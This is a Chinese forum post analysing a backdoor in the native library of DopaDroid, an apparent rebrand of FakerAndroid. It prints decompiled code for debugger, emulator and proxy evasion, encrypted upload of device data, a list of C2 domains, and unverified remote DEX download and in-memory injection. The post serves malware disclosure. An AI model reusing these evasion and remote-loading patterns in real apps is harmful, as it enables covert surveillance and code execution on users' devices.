> 本文由 [简悦 SimpRead](http://ksria.com/simpread/) 转码， 原文地址 [bbs.kanxue.com](https://bbs.kanxue.com/thread-293854.htm)

> 看雪安全社区是一个非营利性质的技术交流平台，致力于汇聚全球的安全研究者和开发者，专注于软件与系统安全、逆向工程、漏洞研究等领域的深度技术讨论与合作。

逛论坛偶然刷到一篇关于 [Apk 二次开发成 Android 工程的帖子](https://bbs.kanxue.com/thread-293843.htm)，点开一看越看越眼熟——这不就是 18 年大名鼎鼎的 FakerAndroid 项目吗，换了个皮重新上线了？当初 FakerAndroid 上线没几天就删库跑路，后来被曝夹带广告后门，用它重打包出来的应用一打开就跳快应用广告。既然改名叫 [DopaDroid](https://bbs.kanxue.com/elink@f75K9s2c8@1M7s2y4Q4x3@1q4Q4x3V1k6Q4x3V1k6Y4K9i4c8Z5N6h3u0Q4x3X3g2U0L8$3#2Q4x3V1k6V1L8%4m8S2P5r3W2G2i4K6u0r3c8r3!0H3j5f1c8J5L8$3W2V1) 了，干脆拉下来看一眼，顺手翻出之前留存的 FakerAndroid 老版本（`support 1.0.38`）和现在的 DopaDroid（`support 1.0.23`）做个对比，看看这回后门藏在哪

DopaDroid 的开源工程代码看着挺干净，但是整个项目有两个明显的闭源模块：自定义的 Gradle 插件，通过 AAR 引进去的 native 静态库。回到工程自带的胶水代码，在 JNI_OnLoad 和 Java_com_android_boot_App_fakeDex 两处都看到了对 libtool.a 的调用

![](https://bbs.kanxue.com/upload/attach/202612/953698_ANUSP9KF8UTHQ7A.webp)![](https://bbs.kanxue.com/upload/attach/202612/953698_TG73WRZ8XQ78FNZ.webp)

ida 中加载 libtool.a, 符号基本都保留，工程没有进行混淆，只是对字符串做了简单编码。先看入口 `dopa.cpp.o::onJniLoad`：

```
__int64 __fastcall onJniLoad(__int64 jpoxvm)
{
  _QWORD v3[2]; // [xsp+0h] [xbp-30h] BYREF

  v3[1] = *(_QWORD *)(_ReadStatusReg(TPIDR_EL0) + 40);
  ::jpoxvm = jpoxvm;
  if ( (*(unsigned int (__fastcall **)(__int64, _QWORD *, __int64))(*(_QWORD *)jpoxvm + 48LL))(jpoxvm, v3, 65542) )
    return 0;
  if ( (checkEnvironment(jpoxvm) & 1) != 0 )
    return 65542;
  return 0;
}

```

顺着 `onJniLoad` 和 `loadDex`（老版 FakerAndroid 里叫 `fakeDex`）往下跟，很快就发现整个库其实是**明暗两条线**：

*   **明线（正常功能）**：`loadDex` 调进 `sys.cpp.o::collapse_dex_install`，通过 `AssetManager` 读取 APK 自带的资产文件，核对 `name`、`size`、`crc` 后按需解包（`unpack_data_from_asset`），再调 `install_dex` 把 DEX 挂到进程里。        
    
*   **暗线（核心后门）**：不管走 `onJniLoad` 还是 `loadDex`，一上来都会调 `checkEnvironment`。名字起得人畜无害，点进去一看，里面通过 `hol.cpp.o` 里的 `Holmes` 拉起了一个后台线程，专门负责摸底设备、绕过检测、连 C2 下发载荷并注入执行。        
    

Holmes 拉起后台线程后，先拿到 JNI 环境，再反射调用 ActivityThread.currentApplication() 获取 Application 和 Context。拿到 Context 之后，就会 hol.cpp.o::doholmes 里构造一个 Local 对象（loc.cpp.o::Local::Local），把设备和应用信息扫了一遍

从`Local::toJson` 序列化出来的字段来看，会上报的信息非常全：

*   **设备与环境**：系统版本（`os`）、机型（`mobile`）、语言（`language`）、USB 连接状态（`con`）、开发者模式状态（`md`）。        
    
*   **宿主 App 信息**：包名（`packageName`）、应用名（`appName`）、首次安装与最后更新时间（`firstInstallTime`、`lastUpdateTime`）、是否可调试（`appDebug`）、版本号 / 版本名（`appVCode`、`appVName`）、APK 签名和 CRC（`apkSign`、`apkCrc`）、进程名（`processName`）。        
    
*   **本地 DEX 信息**：DEX 版本、名称和签名（`dVersion`、`dName`、`dSign`）。        
    

> 对比老版 FakerAndroid 发现一个小变化：老版在 `Local::Local` 里还会调 `getAndroidId` 采集并上报 `androidId`，新版 DopaDroid 把这个字段删掉了，但在反分析对抗上明显加码了。    
> 
> ![](https://bbs.kanxue.com/upload/attach/202612/953698_ZZFQQGXVYYRVUVC.webp)

采集完信息后，doholmes 并没有急着发请求，而是先过了两道门控：

```
Local local(env, applicationContext);
if (local.isDeving()) {
    return 0;
}
if (isProxy(env)) {
    return 0;
}
// 通过检测后，才开始序列化数据并发请求

```

只要命中 isDeving() 或 isProxy()，直接 return 0 装死。对比两版 Local::isDeving() 的汇编实现，能明显感觉到作者当年被扒之后 “长记性” 了：

*   老版 FakerAndroid 很粗糙，只看 usbConnected && developerModeEnabled（插着 USB 且开了开发者模式才退）；另外多了一个语言判断：如果 !local.isZh() 且当前不是第 5 轮，就返回 2，让线程回调切到第 5 轮去请求。        
    
*   新版 DopaDroid 直接把常见的逆向环境全拉黑了，恢复出来的伪代码如下        
    

```
bool Local::isDeving() {
    return javaDebuggerConnected      // +0x6c: android.os.Debug.isDebuggerConnected()
        || appDebuggable              // +0x160: 应用可调试标记
        || nativeDebuggerAttached     // +0x6b: 读 /proc/self/status 检查 TracerPid
        || emulatorPropertiesMatched  // +0x6a: 检查 ro.kernel.qemu / ro.hardware / ro.product.name 是否含 goldfish / ranchu / qemu
        || (usbConnected && developerModeEnabled); // +0x68 && +0x69
}

```

前四项任意中一个直接退出，后两项同时满足也退出。

抓包对抗也做了两层：

1.  isProxy 会读 Java 系统属性 http.proxyHost 和 http.proxyPort，发现挂了代理直接不发包；        
    
2.  就算把 isProxy 干掉，后面真正发请求（top.cpp.o::fetch）时，它调的是 url.openConnection(Proxy.NO_PROXY)，强行绕过系统代理，常规挂代理工具根本抓不到。        
    

此外，在后台线程的轮次控制（hol.cpp.o::normalCallBack）上，DopaDroid 也比老版更谨慎。首轮调用 doholmes(env, 1)，如果返回 -1（失败），会先 sleep(60) 等一分钟再试第 2 轮，再失败又 sleep(60) 试第 3 轮，最后再试第 4 轮；如果返回 2 则直接走第 5 轮。老版 FakerAndroid 失败重试是连着打的，没有那两次 60 秒的延迟。

所有环境检测都绕过去之后，`doholmes` 就开始和服务端通信了。加解密链路两版基本一致，只是 FakerAndroid 把加解密包成了 `encode`/`decode` 函数，DopaDroid 直接在 `doholmes` 里调：

```
local.toJson(root);
char* jsonText = cJSON_PrintUnformatted(root);
padded = PKCS5Padding(jsonText, 8);
encrypted = DES3_CBC_Encrypt(encryptContext, padded);
requestBody = base64_encode(encrypted);
responseText = fetch(env, selectedEndpoint, requestBody);

// 收到响应后逆向解包
responseBytes = base64_decode(responseText);
plaintext = DES3_CBC_Decrypt(decryptContext, responseBytes);
jsonBytes = depkcs5padding(plaintext);
responseRoot = cJSON_Parse(jsonBytes);

```

底层 `top.cpp.o::fetch` 是用 JNI 反射调 Java 的 `HttpURLConnection`，设置了 `setDoOutput(true)`、`setDoInput(true)` 以及 `Content-Type: application/json`、`utf-8`，按 Android 默认行为就是发 POST 请求，再用 `BufferedReader.readLine()` 把响应读回来。

硬编码的 C2 域名藏在 `fork.cpp.o` 的几个函数里，顺手全扒了出来，方便大家做流量审计或日志排查：

**DopaDroid 1.0.23 控制面地址（共 13 个）：**

<table><thead><tr><th>HTTPS 主机 &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</th><th>路径 &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</th><th>来源函数 &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</th></tr></thead><tbody><tr><td><code>m.lodxio.com</code>、<code>dev.lodxio.com</code>、<code>stat.lodxio.com</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>/tk/os</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>fork.cpp.o::l</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td></tr><tr><td><code>tk.playingstone.com</code>、<code>stat.playingstone.com</code>、<code>e.playingstone.com</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>/ms/ams</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>fork.cpp.o::m</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td></tr><tr><td><code>dt.greplay.com</code>、<code>sk.greplay.com</code>、<code>stat.greplay.com</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>/stat/os</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>fork.cpp.o::n</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td></tr><tr><td><code>xio.letax.org</code>、<code>plx.letax.org</code>、<code>slx.letax.org</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>/lat/as</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>fork.cpp.o::o</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td></tr><tr><td><code>u.letax.org</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>/ums/ams</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>fork.cpp.o::p</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td></tr></tbody></table>

**作为对照，老版 FakerAndroid 1.0.38 的地址（共 7 个）：**

<table><thead><tr><th>HTTPS 主机 &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</th><th>路径 &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</th><th>来源函数 &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</th></tr></thead><tbody><tr><td><code>dt.ianpei.com</code>、<code>sock.ianpei.com</code>、<code>stat.ianpei.com</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>/stat/os</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>fork.cpp.o::m</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td></tr><tr><td><code>m.koloror.com</code>、<code>dev.koloror.com</code>、<code>stat.koloror.com</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>/tk/os</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>fork.cpp.o::o</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td></tr><tr><td><code>u.koloror.com</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>/ms/ams</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td><td><code>fork.cpp.o::p</code> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;</td></tr></tbody></table>

服务端返回的加密 JSON 解开后，客户端会先取 rem 对象，根据里面的 download、zipurl 和 remValue 决定下一步动作：

```
rem = cJSON_GetObjectItem(responseRoot, "rem");
if (rem == nullptr) {
    return 0;
}

// 1. 下载并解压远端 DEX
download = cJSON_GetObjectItem(rem, "download");
if (download != nullptr && download->valueint == 1) {
    zipurl = cJSON_GetObjectItem(rem, "zipurl");
    dlx(env, zipurl->valuestring, workingDirectory, zipFileName);
    unZipData(zipPath, dexPath); // MiniZip 遍历，专挑 classes.dex 落盘
}

// 2. 控制分支：远程退进程 or 注入执行
remValue = cJSON_GetObjectItem(rem, "remValue");
if (remValue != nullptr && remValue->valueint == 3) {
    exit(0);
}
if (remValue != nullptr && remValue->valueint == 1) {
    checkAndInstallNet(env, context, dexPath, optDirectory);
    callOnTactful(env, context);
}

```

这里有三个点挺值得注意：

1.  top.cpp.o::dlx 下载 ZIP 用的是响应里动态给的 zipurl（GET 请求），所以实际下载载荷的域名不一定在上面那张控制面清单里；        
    
2.  服务端只要回一个 remValue == 3，客户端就会直接 exit(0)，相当于顺手留了个远程杀进程的开关；        
    
3.  整条下载到加载的链路里，没有看到任何签名校验或哈希校验（前面上报的 apkSign、apkCrc 只是收宿主信息用的），服务端下发什么 classes.dex，客户端就照单全收。        
    

`checkAndInstallNet 最终会调到 helper.cpp.o::install_dex——和明线加载本地资产用的是同一个安装函数。它按 Android SDK 版本分派到 v14 / v19 / v23 / v24 / v26 几套兼容路径。拿主流的 API 26+（v26_install_dex）来说，核心就是经典的内存加载 + dexElements 数组合并：`

```
pathList = applicationClassLoader.pathList;
byteBuffers = toByteBuffers(dexFiles);
extraElements = pathList.makeInMemoryDexElements(byteBuffers, exceptions);
expandFieldArray(env, pathList, "dexElements", extraElements);

```

`expandFieldArray 把原来的 dexElements 和新生成的 extraElements 拼成新数组（旧在前、新在后），再写回 pathList.dexElements。DEX注入进当前进程后，紧接着hol.cpp.o::callOnTactful 调用，直接拉起远端代码里的固定入口类：`

```
ClassLoader loader = context.getClassLoader();
Class<?> entry = loader.loadClass("holmes/bridge/core/AcceptorImpl");
Object instance = JNI_NewObject(entry, "<init>", "()V");
JNI_CallVoidMethod(instance, "onTactful", "(Ljava/lang/Object;)V", context);

```

`把当前应用的 Context 往 AcceptorImpl.onTactful() 里传递后，服务端下发的dex文件就可以直接执行`

**DopaDroid 就是 FakerAndroid 的换皮升级版，虽然云端下发的 dex 文件没有抓到，部分内容靠 AI 分析可能有些出入，但是本地藏的后门 * _环境检测 ->dex 下发 -> 加载调用 *_ 链路清晰，已经是 2026 年 AI 时代了，居然还在搞这种小动作！！！**

**附件上传了分析的样本 aar 库，最新的也可以去 maven 自行下载:[https://repo.maven.apache.org/maven2/org/dopadroid/tools/build/support/1.0.23/](https://bbs.kanxue.com/elink@722K9s2c8@1M7s2y4Q4x3@1q4Q4x3V1k6Q4x3V1k6J5k6i4m8G2i4K6u0W2L8h3q4$3k6h3&6Q4x3X3g2S2M7r3q4U0K9r3g2Q4x3X3g2G2M7X3N6Q4x3V1k6E0j5i4k6W2L8U0u0Q4x3V1k6G2M7X3N6Q4x3V1k6V1L8%4m8S2k6s2u0G2K9h3c8Q4x3V1k6@1L8$3!0D9M7#2)9J5c8X3u0#2K9h3I4V1i4K6u0r3M7%4g2H3M7r3!0J5N6q4)9J5c8U0q4Q4x3X3f1H3i4K6u0W2x3U0y4Q4x3V1j5%60.)**

[冰与火的战歌：Windows 内核攻防实战高级班！从零到实战，融合 AI 与 Windows 内核攻防全技术栈，打造具备自动化能力的内核开发高手。](https://www.kanxue.com/book-section_list-227.htm)

最后于 1 小时前 被 wx_嗨编辑 ，原因：